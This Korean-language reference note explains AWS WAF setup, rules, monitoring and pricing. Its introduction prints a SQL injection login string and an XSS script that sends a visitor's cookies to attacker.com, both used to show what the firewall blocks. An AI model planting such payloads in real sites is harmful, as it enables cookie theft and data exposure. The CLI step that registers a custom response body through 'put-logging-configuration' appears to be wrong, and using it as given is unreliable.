---
title: AWS WAF (Web Application Firewall)
tags: [aws, security, cdn, cloud]
updated: 2026-12-09
---

# AWS WAF (Web Application Firewall)

## 개요

WAF는 웹 애플리케이션을 보호하는 방화벽이다. HTTP/HTTPS 요청을 검사해서 악의적인 트래픽을 차단한다. SQL Injection, XSS, DDoS 공격을 방어한다. ALB, CloudFront, API Gateway 앞단에 배치한다. 붙일 수 있는 리소스는 이 셋만이 아니고 NLB처럼 붙일 수 없는 것도 있다. 전체 목록은 [연결 가능한 리소스](#연결-가능한-리소스)에 정리했다.

### 왜 필요한가

웹 애플리케이션은 공격에 노출되어 있다.

#### 문제 상황 1: SQL Injection

로그인 폼에 악의적인 입력을 한다.

```
Username: admin' OR '1'='1
Password: anything
```

입력값이 그대로 쿼리에 붙는 취약한 코드에서는 이런 쿼리가 만들어진다.

```sql
SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='anything'
```

`'1'='1'`은 항상 참이다. 모든 사용자 정보가 노출된다.

이 문제를 코드에서 막으려면 애플리케이션 코드를 수정해야 한다. 시간이 걸리고, 이미 배포된 코드는 취약한 채로 남는다.

WAF는 SQL Injection 패턴을 탐지한다.

```
admin' OR '1'='1
```

이런 패턴이 있으면 요청을 차단한다. 애플리케이션까지 도달하지 않는다.

#### 문제 상황 2: XSS (Cross-Site Scripting)

게시판에 스크립트를 삽입한다.

```html
<script>
  document.location='http://attacker.com/steal?cookie='+document.cookie
</script>
```

다른 사용자가 게시글을 보면 쿠키가 탈취된다.

WAF는 `<script>` 태그를 포함한 요청을 차단한다. XSS 공격이 차단된다.

#### 문제 상황 3: DDoS 공격

초당 10만 개 요청을 보낸다. 서버가 과부하된다. 정상 사용자가 접근할 수 없다.

WAF 규칙으로 세 가지를 막는다.

- 같은 IP에서 초당 100개 이상 요청하면 차단
- 특정 국가의 IP를 차단
- 알려진 봇 IP를 차단

공격 트래픽이 서버에 도달하지 않는다.

## 핵심 개념

### Web ACL (Access Control List)

규칙들의 집합이다. 어떤 트래픽을 허용하고 차단할지 정의한다.

Web ACL은 세 가지로 구성된다.

- Rules: 개별 규칙
- Default Action: 규칙에 매칭되지 않는 요청의 처리 (Allow/Block)
- Priority: 규칙 실행 순서

### Rules (규칙)

트래픽을 검사하는 조건이다. 조건에 매칭되면 Action을 실행한다.

Action은 네 가지다.

- **Allow**: 허용
- **Block**: 차단
- **Count**: 카운트만 (차단하지 않음, 테스트용)
- **CAPTCHA**: 캡차 요구

### 요청 평가 흐름

Web ACL은 규칙을 Priority가 작은 것부터 하나씩 평가한다. Allow와 Block은 그 자리에서 평가가 끝난다. Count는 기록만 하고 다음 규칙으로 넘어간다. CAPTCHA는 유효한 토큰이 있으면 통과해서 다음 규칙으로 넘어가고, 토큰이 없거나 만료됐으면 퍼즐 응답이 나간다. 아래 흐름에서 평가가 끝나는 지점과 계속 이어지는 지점을 구분해서 본다.

```mermaid
flowchart TD
    A["요청이 리스너에 도달"] --> B["Web ACL 평가 시작"]
    B --> C{"다음 규칙이 있는가"}
    C -- "없음" --> D{"Default Action"}
    C -- "있음" --> E["Priority 낮은 규칙부터 조건 검사"]
    E --> F{"조건 매칭"}
    F -- "매칭 안 됨" --> C
    F -- "매칭됨" --> G{"규칙 Action"}
    G -- "Allow" --> H["평가 종료, 대상으로 전달"]
    G -- "Block" --> I["평가 종료, 403 등 차단 응답"]
    G -- "Count" --> J["메트릭에 기록"]
    J --> C
    G -- "CAPTCHA" --> K{"유효한 CAPTCHA 토큰"}
    K -- "있음" --> C
    K -- "없음" --> L["평가 종료, 퍼즐 응답"]
    D -- "Allow" --> H
    D -- "Block" --> I
```

Count 규칙 뒤에 Block 규칙이 있으면 같은 요청이 Count로 기록되고 Block에서 차단된다. 테스트용 Count 규칙을 Priority 앞쪽에 두면 로그에 카운트가 남았는데도 실제로는 뒤 규칙이 막는 경우가 생긴다. Count가 뜬다고 요청이 통과한다는 뜻은 아니다.

### Rule Statements

규칙의 조건을 정의한다.

조건으로 쓸 수 있는 종류는 다음과 같다.

- **IP Set**: 특정 IP 주소 또는 CIDR 블록
- **Geo Match**: 국가 기반
- **Size Constraint**: 요청 크기
- **SQL Injection**: SQL Injection 패턴
- **XSS**: XSS 패턴
- **String Match**: 특정 문자열 포함
- **Rate Limit**: 요청 빈도 제한
- **Regex Pattern**: 정규 표현식 매칭

### Managed Rule Groups

AWS와 파트너사가 제공하는 미리 정의된 규칙 그룹이다. 바로 사용할 수 있다.

AWS Managed Rules에는 이런 그룹이 있다.

- **Core Rule Set (CRS)**: OWASP Top 10 방어
- **Known Bad Inputs**: 알려진 공격 패턴
- **SQL Database**: SQL Injection 방어
- **Linux Operating System**: Linux 시스템 공격 방어
- **PHP Application**: PHP 취약점 방어
- **WordPress Application**: WordPress 공격 방어

### Capacity Units (WCU)

규칙의 복잡도를 나타낸다. Web ACL은 최대 1,500 WCU까지 사용할 수 있다.

규칙별 WCU 예시는 이렇다.

- IP Set 매칭: 1 WCU
- String 매칭: 10 WCU
- Regex 매칭: 25 WCU
- Managed Rule Group: 50-700 WCU

복잡한 규칙일수록 높은 WCU를 사용한다.

## 연결 가능한 리소스

Web ACL은 아무 리소스에나 붙지 않는다. `create-web-acl`의 `--scope`에 따라 붙일 수 있는 대상이 갈린다.

| 리소스 | Scope | 연결 방법 |
|---|---|---|
| ALB | REGIONAL | `associate-web-acl` |
| API Gateway REST API stage | REGIONAL | `associate-web-acl` (stage ARN) |
| AppSync GraphQL API | REGIONAL | `associate-web-acl` |
| Cognito User Pool | REGIONAL | `associate-web-acl` |
| App Runner 서비스 | REGIONAL | `associate-web-acl` |
| Verified Access 인스턴스 | REGIONAL | `associate-web-acl` |
| CloudFront 배포 | CLOUDFRONT (글로벌) | 배포 설정에 Web ACL ARN 지정 |
| NLB | 연결 불가 | 해당 없음 |

REGIONAL Web ACL은 리소스와 같은 리전에 만든다. 서울 리전 ALB에는 서울 리전에서 만든 Web ACL만 붙는다. CLOUDFRONT scope는 API 호출 리전을 us-east-1로 고정해야 한다. 서울 리전으로 `--scope CLOUDFRONT`를 호출하면 거부된다.

API Gateway는 REST API의 stage에만 붙는다. HTTP API와 WebSocket API는 대상이 아니다. HTTP API 앞에 WAF가 필요하면 CloudFront를 앞에 두고 거기에 붙이는 방식으로 돌아간다.

NLB는 L4 로드밸런서라 HTTP 요청을 파싱하지 않는다. WAF가 검사할 URL·헤더·바디가 NLB 단계에는 없어서 연결 자체가 막혀 있다. 대안 구성(CloudFront 앞단, NLB 뒤에 ALB 두기, GWLB 등)은 [NLB WAF와 ALB WAF의 차이](NLB_vs_ALB_WAF.md)에 정리했다.

## 기본 설정

### Web ACL 생성

콘솔에서는 이 순서로 만든다.

1. WAF & Shield 콘솔
2. "Create web ACL" 클릭
3. 이름 입력
4. 리소스 타입 선택 (CloudFront 배포는 Global 항목, 나머지 ALB·API Gateway·AppSync·Cognito·App Runner·Verified Access는 Regional 항목)
5. 리전 선택 (Global을 고르면 us-east-1로 고정된다)
6. 리소스 연결
7. 규칙 추가
8. Default action 설정
9. 생성

CLI로는 이렇게 만든다.

```bash
aws wafv2 create-web-acl \
  --name my-web-acl \
  --scope REGIONAL \
  --default-action Allow={} \
  --region us-west-2 \
  --rules file://rules.json \
  --visibility-config \
    SampledRequestsEnabled=true,\
    CloudWatchMetricsEnabled=true,\
    MetricName=MyWebACL
```

Scope는 리소스 종류에 따라 정한다.

- **REGIONAL**: ALB, API Gateway (리전별)
- **CLOUDFRONT**: CloudFront (글로벌)

### ALB에 연결

CLI로 연결한다.

```bash
aws wafv2 associate-web-acl \
  --web-acl-arn arn:aws:wafv2:us-west-2:123456789012:regional/webacl/my-web-acl/a1b2c3d4 \
  --resource-arn arn:aws:elasticloadbalancing:us-west-2:123456789012:loadbalancer/app/my-alb/1234567890abcdef
```

ALB로 들어오는 모든 트래픽이 WAF를 거친다.

### 연결 결과 확인

`associate-web-acl`은 성공해도 출력이 없다. 붙었는지는 반대 방향으로 조회해서 확인한다.

```bash
aws wafv2 get-web-acl-for-resource \
  --resource-arn arn:aws:elasticloadbalancing:us-west-2:123456789012:loadbalancer/app/my-alb/1234567890abcdef \
  --region us-west-2
```

연결돼 있으면 Web ACL 정보가 나오고, 없으면 `WebACL` 항목 없이 빈 결과가 나온다. 배포 스크립트 끝에 이 조회를 넣고 응답의 ARN이 기대한 값인지 비교해 두면, 다른 Web ACL이 붙어 있는 상태를 놓치지 않는다. 리소스 ARN의 리전과 `--region`이 다르면 리소스를 못 찾는다는 오류가 난다. 오류 문구만 보고 ALB 문제로 착각하기 쉬우니 리전부터 맞춰 본다.

해제는 `disassociate-web-acl`을 쓴다.

```bash
aws wafv2 disassociate-web-acl \
  --resource-arn arn:aws:elasticloadbalancing:us-west-2:123456789012:loadbalancer/app/my-alb/1234567890abcdef \
  --region us-west-2
```

### 한 ALB에는 Web ACL이 하나만 붙는다

ALB 하나에 붙는 Web ACL은 1개다. 규칙을 용도별로 Web ACL 여러 개로 나눠 겹쳐 붙이는 구성은 안 된다. 규칙을 나누고 싶으면 한 Web ACL 안에서 Priority로 구분하거나 Rule Group으로 묶는다. 이 제약 때문에 Web ACL 하나가 커지고, 그러면 WCU 한도(기본 1,500)에 먼저 부딪힌다.

### 여러 ALB가 Web ACL 하나를 공유할 때

반대 방향은 가능하다. Web ACL 하나를 ALB 여러 개에 붙일 수 있다. 서비스마다 같은 기본 규칙을 쓸 때 편하다. 대신 이런 점이 따라온다.

- WCU는 연결된 리소스 수와 무관하다. WCU는 Web ACL이 가진 규칙의 합이라서 ALB를 몇 개 붙여도 늘지 않는다. 한도에 걸리는 원인은 항상 규칙 쪽이다.
- 메트릭이 Web ACL·규칙 단위로 집계된다. `BlockedRequests`가 급증해도 어느 ALB로 온 요청인지는 메트릭만으로 구분되지 않는다. 구분이 필요하면 로그의 `httpSourceId`(리소스 식별자)나 `Host` 헤더로 쪼갠다.
- 규칙 하나를 고치면 연결된 모든 ALB에 같이 나간다. 한 서비스 때문에 Count로 돌린 규칙이 다른 서비스의 규칙 동작까지 바꾼다. 서비스별로 예외가 다르면 Web ACL을 분리하는 편이 안전하다.
- Rate-based 규칙의 한도도 Web ACL 규칙에 하나로 박혀 있다. 서비스별로 한도를 다르게 두려면 scope-down 문에 `Host` 헤더 조건을 넣거나 Web ACL을 나눈다.

### 연결과 해제 후 반영 지연

연결·해제·규칙 변경은 API가 성공을 돌려줘도 즉시 반영되지 않는다. 반영에는 시간이 걸리고, 길어지는 경우도 있다. 해제 직후에 요청을 보내 "아직 차단된다"고 판단하면 안 된다. 점검 작업에서 WAF를 잠시 떼는 경우에는 해제 후 몇 분 두고 확인하고, 다시 붙일 때도 그만큼 비는 구간이 있다고 가정한다.

### CloudFront와 ALB에 이중으로 걸 때

CloudFront에 CLOUDFRONT scope Web ACL을, 오리진 ALB에 REGIONAL Web ACL을 따로 붙일 수 있다. 두 Web ACL은 서로 다른 객체라 규칙, 메트릭, 로그가 각자 쌓인다. 요청은 CloudFront 쪽을 먼저 지나고, 거기서 차단되면 ALB까지 가지 않는다.

```mermaid
flowchart LR
    U["클라이언트"] --> CF["CloudFront 엣지"]
    CF --> W1{"CloudFront Web ACL<br/>CLOUDFRONT scope, us-east-1"}
    W1 -- "Block" --> B1["엣지에서 차단<br/>ALB 로그에 안 남음"]
    W1 -- "Allow" --> ALB["ALB 리스너"]
    ALB --> W2{"ALB Web ACL<br/>REGIONAL scope"}
    W2 -- "Block" --> B2["ALB에서 차단<br/>CloudFront 로그에는 응답 코드만 남음"]
    W2 -- "Allow" --> T["타겟 그룹"]
```

어느 쪽에서 막혔는지는 응답과 로그로 가린다. 응답 헤더에 `X-Cache: Error from cloudfront`가 있고 ALB 액세스 로그에 요청이 없으면 CloudFront Web ACL에서 막힌 것이다. ALB 액세스 로그에 403이 남아 있거나 REGIONAL Web ACL 로그에 BLOCK이 있으면 ALB 쪽이다. Web ACL마다 메트릭 이름 공간이 다르니 알람도 각각 건다.

두 곳에 같은 규칙을 중복해서 넣으면 WCU와 요청 비용이 두 번 나간다. 보통 IP·국가·Rate 같은 가벼운 규칙은 CloudFront에, 앱 특화 규칙과 Managed Rule Group은 ALB에 두는 식으로 나눈다. ALB 쪽 IP 기반 규칙은 CloudFront를 거치면 클라이언트 IP 대신 CloudFront 엣지 IP를 보게 되므로 `X-Forwarded-For` 기준으로 매칭하도록 설정해야 한다. 자세한 사례는 [NLB WAF와 ALB WAF의 차이](NLB_vs_ALB_WAF.md)에 있다.

## 규칙 작성

### IP 차단

특정 IP 주소를 차단한다.

먼저 IP Set을 만든다.

```bash
aws wafv2 create-ip-set \
  --name blocked-ips \
  --scope REGIONAL \
  --ip-address-version IPV4 \
  --addresses 203.0.113.0/24 198.51.100.5/32 \
  --region us-west-2
```

그 IP Set을 참조하는 규칙을 만든다.

```json
{
  "Name": "BlockBadIPs",
  "Priority": 0,
  "Statement": {
    "IPSetReferenceStatement": {
      "Arn": "arn:aws:wafv2:us-west-2:123456789012:regional/ipset/blocked-ips/a1b2c3d4"
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "BlockBadIPs"
  }
}
```

`203.0.113.0/24`와 `198.51.100.5`에서 오는 요청을 차단한다.

### 국가 차단

특정 국가의 IP를 차단한다.

```json
{
  "Name": "BlockCountries",
  "Priority": 1,
  "Statement": {
    "GeoMatchStatement": {
      "CountryCodes": ["KP", "IR"]
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "BlockCountries"
  }
}
```

북한과 이란에서 오는 요청을 차단한다.

### Rate Limiting

같은 IP에서 너무 많은 요청이 오면 차단한다.

```json
{
  "Name": "RateLimit",
  "Priority": 2,
  "Statement": {
    "RateBasedStatement": {
      "Limit": 2000,
      "AggregateKeyType": "IP"
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "RateLimit"
  }
}
```

5분 동안 같은 IP에서 2,000개 이상 요청하면 차단한다. DDoS 공격을 방어한다.

### SQL Injection 방어

```json
{
  "Name": "BlockSQLInjection",
  "Priority": 3,
  "Statement": {
    "SqliMatchStatement": {
      "FieldToMatch": {
        "AllQueryArguments": {}
  },
      "TextTransformations": [
        {
          "Priority": 0,
          "Type": "URL_DECODE"
        },
        {
          "Priority": 1,
          "Type": "HTML_ENTITY_DECODE"
        }
      ]
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "BlockSQLInjection"
  }
}
```

쿼리 파라미터에서 SQL Injection 패턴을 찾는다. 발견되면 차단한다.

`FieldToMatch`는 어디를 검사할지 지정한다.

- **AllQueryArguments**: 쿼리 파라미터 전체
- **Body**: 요청 본문
- **UriPath**: URL 경로
- **SingleHeader**: 특정 헤더

`TextTransformations`는 검사 전에 텍스트를 변환한다. URL 인코딩이나 HTML 엔티티를 디코드한다. 우회 공격을 방어한다.

### XSS 방어

```json
{
  "Name": "BlockXSS",
  "Priority": 4,
  "Statement": {
    "XssMatchStatement": {
      "FieldToMatch": {
        "Body": {
          "OversizeHandling": "CONTINUE"
        }
      },
      "TextTransformations": [
        {
          "Priority": 0,
          "Type": "NONE"
        }
      ]
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "BlockXSS"
  }
}
```

요청 본문에서 XSS 패턴을 찾는다. `<script>` 태그 등이 있으면 차단한다.

### 특정 경로 허용

관리자 페이지를 특정 IP에서만 접근하도록 한다.

```json
{
  "Name": "AllowAdminFromOffice",
  "Priority": 5,
  "Statement": {
    "AndStatement": {
      "Statements": [
        {
          "ByteMatchStatement": {
            "SearchString": "/admin",
            "FieldToMatch": {
              "UriPath": {}
            },
            "TextTransformations": [
              {
                "Priority": 0,
                "Type": "NONE"
              }
            ],
            "PositionalConstraint": "STARTS_WITH"
          }
        },
        {
          "NotStatement": {
            "Statement": {
              "IPSetReferenceStatement": {
                "Arn": "arn:aws:wafv2:...:ipset/office-ips/..."
              }
            }
          }
        }
      ]
    }
  },
  "Action": {
    "Block": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "AllowAdminFromOffice"
  }
}
```

이 규칙은 세 조건이 맞으면 동작한다.

- URL이 `/admin`으로 시작하고
- IP가 `office-ips` Set에 없으면
- 차단

사무실 IP에서만 관리자 페이지에 접근할 수 있다.

## Managed Rule Groups 사용

AWS가 제공하는 규칙을 사용한다. 빠르게 보안을 강화한다.

### Core Rule Set

OWASP Top 10을 방어한다.

```json
{
  "Name": "AWSManagedRulesCommonRuleSet",
  "Priority": 10,
  "Statement": {
    "ManagedRuleGroupStatement": {
      "VendorName": "AWS",
      "Name": "AWSManagedRulesCommonRuleSet"
    }
  },
  "OverrideAction": {
    "None": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "AWSManagedRulesCommonRuleSet"
  }
}
```

방어하는 항목은 다음과 같다.

- SQL Injection
- XSS
- Path Traversal
- Command Injection
- Local File Inclusion (LFI)
- Remote File Inclusion (RFI)

### Known Bad Inputs

알려진 악의적인 입력을 차단한다.

```json
{
  "Name": "AWSManagedRulesKnownBadInputsRuleSet",
  "Priority": 11,
  "Statement": {
    "ManagedRuleGroupStatement": {
      "VendorName": "AWS",
      "Name": "AWSManagedRulesKnownBadInputsRuleSet"
    }
  },
  "OverrideAction": {
    "None": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "AWSManagedRulesKnownBadInputsRuleSet"
  }
}
```

CVE에 등록된 취약점을 악용하는 요청을 차단한다.

### 특정 규칙 비활성화

Managed Rule Group의 특정 규칙이 False Positive를 발생시키면 비활성화한다.

```json
{
  "Name": "AWSManagedRulesCommonRuleSet",
  "Priority": 10,
  "Statement": {
    "ManagedRuleGroupStatement": {
      "VendorName": "AWS",
      "Name": "AWSManagedRulesCommonRuleSet",
      "ExcludedRules": [
        {
          "Name": "SizeRestrictions_BODY"
        }
      ]
    }
  },
  "OverrideAction": {
    "None": {}
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "AWSManagedRulesCommonRuleSet"
  }
}
```

`SizeRestrictions_BODY` 규칙을 비활성화한다. 큰 요청 본문을 허용한다.

## 실무 패턴

### Count 모드로 테스트

새 규칙을 추가할 때 바로 차단하면 정상 트래픽도 차단될 수 있다. 먼저 Count 모드로 테스트한다.

```json
{
  "Name": "TestRule",
  "Priority": 100,
  "Statement": {
    "SqliMatchStatement": {
      "FieldToMatch": {
        "AllQueryArguments": {}
      },
      "TextTransformations": [
        {
          "Priority": 0,
          "Type": "URL_DECODE"
        }
      ]
    }
  },
  "Action": {
    "Count": {}  // 차단하지 않고 카운트만
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "TestRule"
  }
}
```

Count 모드에서는 이렇게 동작한다.

- 규칙에 매칭되는 요청을 차단하지 않는다
- CloudWatch에 메트릭만 기록한다
- 며칠 동안 모니터링한다
- False Positive가 없으면 Block으로 변경한다

### 화이트리스트 우선

차단 규칙보다 허용 규칙을 먼저 실행한다.

모든 국가를 차단하되 미국, 한국, 일본은 허용하는 경우를 보자. 허용 규칙을 Priority 0에, 나머지 차단 규칙을 Priority 1에 둔다.

```json
// Priority 0: 특정 국가 허용
{
  "Name": "AllowSpecificCountries",
  "Priority": 0,
  "Statement": {
    "GeoMatchStatement": {
      "CountryCodes": ["US", "KR", "JP"]
    }
  },
  "Action": {
    "Allow": {}
  }
}

// Priority 1: 나머지 차단
{
  "Name": "BlockOtherCountries",
  "Priority": 1,
  "Statement": {
    "NotStatement": {
      "Statement": {
        "GeoMatchStatement": {
          "CountryCodes": ["US", "KR", "JP"]
        }
      }
    }
  },
  "Action": {
    "Block": {}
  }
}
```

미국/한국/일본 요청은 Priority 0에서 허용된다. Priority 1에 도달하지 않는다.

### 커스텀 에러 페이지

차단된 요청에 커스텀 응답을 보낸다.

```json
{
  "Name": "BlockWithCustomResponse",
  "Priority": 20,
  "Statement": {
    "IPSetReferenceStatement": {
      "Arn": "arn:aws:wafv2:...:ipset/blocked-ips/..."
    }
  },
  "Action": {
    "Block": {
      "CustomResponse": {
        "ResponseCode": 403,
        "CustomResponseBodyKey": "blocked-message"
      }
    }
  },
  "VisibilityConfig": {
    "SampledRequestsEnabled": true,
    "CloudWatchMetricsEnabled": true,
    "MetricName": "BlockWithCustomResponse"
  }
}
```

Custom Response Body는 이렇게 등록한다.

```bash
aws wafv2 put-logging-configuration \
  --resource-arn arn:aws:wafv2:...:webacl/... \
  --custom-response-bodies \
    blocked-message='{ContentType=TEXT_HTML,Content="<h1>Access Denied</h1><p>Your IP has been blocked.</p>"}'
```

차단된 사용자에게 커스텀 메시지를 보여준다.

## 모니터링

### CloudWatch 메트릭

주로 보는 메트릭은 네 가지다.

- **AllowedRequests**: 허용된 요청 수
- **BlockedRequests**: 차단된 요청 수
- **CountedRequests**: Count 모드 요청 수
- **PassedRequests**: 규칙을 거치지 않은 요청 수

각 규칙마다 메트릭이 생성되고 `MetricName`으로 식별한다.

차단 요청 수가 급증하면 알람이 울리게 설정한다.

```bash
aws cloudwatch put-metric-alarm \
  --alarm-name waf-blocked-requests-high \
  --alarm-description "Too many blocked requests" \
  --metric-name BlockedRequests \
  --namespace AWS/WAFV2 \
  --statistic Sum \
  --period 300 \
  --evaluation-periods 1 \
  --threshold 1000 \
  --comparison-operator GreaterThanThreshold
```

5분 동안 1,000개 이상 차단되면 알림을 받는다. 공격이 진행 중일 수 있다.

### 로깅

WAF가 검사한 요청을 로그로 남긴다.

로그는 Kinesis Data Firehose로 전송한다.

```bash
aws wafv2 put-logging-configuration \
  --resource-arn arn:aws:wafv2:us-west-2:123456789012:regional/webacl/my-web-acl/a1b2c3d4 \
  --logging-configuration \
    ResourceArn=arn:aws:wafv2:...:webacl/...,\
    LogDestinationConfigs=arn:aws:firehose:us-west-2:123456789012:deliverystream/aws-waf-logs-my-stream
```

로그에는 이런 항목이 남는다.

- Timestamp
- 요청 IP
- 요청 URL
- HTTP 메서드
- User-Agent
- 매칭된 규칙
- Action (ALLOW/BLOCK)

Firehose로 S3에 저장하면 Athena로 분석할 수 있다. 차단 로그에서 IP별 건수를 세는 쿼리는 이렇다.

```sql
SELECT
  COUNT(*) as count,
  httprequest.clientip as ip,
  action
FROM waf_logs
WHERE action = 'BLOCK'
GROUP BY httprequest.clientip, action
ORDER BY count DESC
LIMIT 10;
```

가장 많이 차단된 IP 10개를 확인한다.

## 비용

### Web ACL 비용

Web ACL은 개당 월 $5.00, 규칙은 개당 월 $1.00이다.

규칙 10개를 둔 Web ACL 1개의 비용은 이렇다.

- Web ACL 1개: $5
- 규칙 10개: $10
- 합계: $15/월

### 요청 비용

100만 요청당 $0.60이다. 월 1억 요청이면 100 × $0.60 = $60/월이다.

### Managed Rule Groups 비용

AWS Managed Rules는 Rule Group에 따라 무료 ~ $10/월이다.

- Core Rule Set: 무료
- Bot Control: $10/월

### 총 비용 예시

Web ACL 1개, 커스텀 규칙 5개, 무료 Managed Rule Groups 2개, 월 5천만 요청을 가정한다.

- Web ACL: $5
- 규칙: 5 × $1 = $5
- 요청: 50 × $0.60 = $30
- 합계: $40/월

## 참고

- AWS WAF 개발자 가이드: https://docs.aws.amazon.com/waf/
- WAF 요금: https://aws.amazon.com/waf/pricing/
- Managed Rules: https://docs.aws.amazon.com/waf/latest/developerguide/aws-managed-rule-groups.html
- 모범 사례: https://docs.aws.amazon.com/waf/latest/developerguide/waf-managed-protections-best-practices.html

